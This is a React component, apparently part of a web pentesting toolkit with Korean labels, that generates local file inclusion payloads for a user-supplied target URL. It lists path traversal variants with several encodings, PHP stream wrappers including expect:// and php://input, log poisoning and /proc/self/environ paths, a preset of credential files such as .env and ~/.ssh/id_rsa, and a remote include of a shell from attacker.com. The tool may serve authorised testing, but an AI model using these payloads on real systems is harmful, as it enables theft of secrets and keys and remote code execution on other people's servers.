import { useState } from 'react'
import { DISCLAIMER, Note, TextInput, Readout } from './shared'

export function LfiPayloadBuilder() {
  const [url, setUrl] = useState('')
  const trimmed = url.trim()
  const base = trimmed || 'https://TARGET/view?file='

  const traversal = [
    { label: 'Standard Traversal', code: '../../../etc/passwd' },
    { label: 'Null Byte (PHP < 5.3)', code: '../../../etc/passwd%00' },
    { label: 'URL Encoding', code: '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd' },
    { label: 'Double Encoding', code: '%252e%252e%252f%252e%252e%252f%252e%252e%252fetc/passwd' },
    { label: 'UTF-8 Overlong', code: '..%c0%af..%c0%af..%c0%afetc/passwd' },
  ]

  const wrappers = [
    { label: 'PHP Filter (Base64)', code: 'php://filter/convert.base64-encode/resource=/etc/passwd' },
    { label: 'PHP Filter (Read)', code: 'php://filter/read=convert.base64-encode/resource=/etc/passwd' },
    { label: 'PHP Expect', code: 'expect://id' },
    { label: 'PHP Data', code: 'data://text/plain;base64,SGVsbG8gd29ybGQ=' },
    { label: 'PHP Input (POST 바디)', code: 'php://input' },
    { label: 'PHAR Archive', code: 'phar://uploads/archive.phar/file.txt' },
    { label: 'ZIP Archive', code: 'zip://uploads/archive.zip#file.txt' },
    { label: 'Iconv Filter Chain (대표 형태)', code: 'php://filter/convert.iconv.UTF-8.UTF-16/resource=TARGET' },
    { label: 'Apache Access Log Poisoning', code: '/var/log/apache2/access.log (User-Agent에 승인된 진단용 PHP 코드 삽입 후 LFI 확인)' },
    { label: 'Process Environment', code: '/proc/self/environ' },
    { label: 'Remote File Include', code: 'http://attacker.com/shell.txt (allow_url_include 활성화 필요)' },
    { label: '민감 파일 프리셋', code: '/etc/passwd\nwp-config.php\n.env\n~/.ssh/id_rsa\nweb.config\n/proc/self/cmdline' },
    { label: 'Windows Traversal', code: '..\\..\\..\\..\\windows\\win.ini' },
    { label: 'Windows Hosts', code: '..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts' },
    { label: 'PHP Filter Chain RCE 참고', code: 'convert.iconv 필터 체인으로 메모리 손상을 유발하는 기법이 알려져 있습니다. 정확한 체인은 재현하지 말고 PHP filter chain generator 같은 자동화 도구를 참고하세요.' },
  ]

  return (
    <div className="payload-builder">
      <Note>{DISCLAIMER}</Note>
      <TextInput label="대상 URL/파라미터" value={url} onChange={setUrl} placeholder="https://example.com/view?file=" />
      
      <div className="payload-readout-group">
        <strong className="payload-group-title">Traversal 변형</strong>
        {traversal.map((p, i) => (
          <Readout key={i} title={p.label} value={base + p.code} wrap="anywhere" />
        ))}
      </div>

      <div className="payload-readout-group">
        <strong className="payload-group-title">PHP Wrapper 조합</strong>
        {wrappers.map((p, i) => (
          <Readout key={i} title={p.label} value={base + p.code} wrap="anywhere" />
        ))}
      </div>
    </div>
  )
}

export default LfiPayloadBuilder
